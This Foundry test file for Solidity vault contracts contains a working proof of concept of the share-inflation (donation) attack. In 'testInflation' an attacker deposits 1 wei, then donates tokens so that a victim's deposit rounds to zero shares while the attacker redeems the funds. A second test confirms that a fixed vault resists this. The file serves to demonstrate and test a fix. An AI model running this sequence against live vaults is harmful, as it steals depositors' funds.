// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
import "forge-std/console2.sol";
import "../src/Token.sol";
import "../src/Vault.sol";
import "../src/VaultFixed.sol";

contract VaultTest is Test {
    Token asset; Vault v; VaultFixed vf;
    address att=address(0xA); address vic=address(0xB);
    function setUp() public {
        asset=new Token();
        v=new Vault(address(asset)); vf=new VaultFixed(address(asset));
        asset.mint(att,2e18); asset.mint(vic,1e18);
    }
    function testInflation() public {
        vm.startPrank(att);
        asset.approve(address(v),1); v.deposit(1);      // 1 wei -> 1 share
        asset.transfer(address(v),1e18);                // donate -> inflate share price
        vm.stopPrank();
        vm.startPrank(vic);
        asset.approve(address(v),1e18);
        uint sh=v.deposit(1e18);                        // rounds to 0 shares
        vm.stopPrank();
        vm.prank(att); uint got=v.redeem(1);
        console2.log("Victim shares:",sh);
        console2.log("Attacker redeemed:",got/1e18);
        assertEq(sh,0);
        assertGt(got,1e18);
    }
    function testFixed() public {
        vm.startPrank(att);
        asset.approve(address(vf),1); vf.deposit(1); asset.transfer(address(vf),1e18);
        vm.stopPrank();
        vm.startPrank(vic);
        asset.approve(address(vf),1e18);
        uint sh=vf.deposit(1e18);
        vm.stopPrank();
        console2.log("Victim shares (fixed):",sh);
        assertGt(sh,0);
    }
}
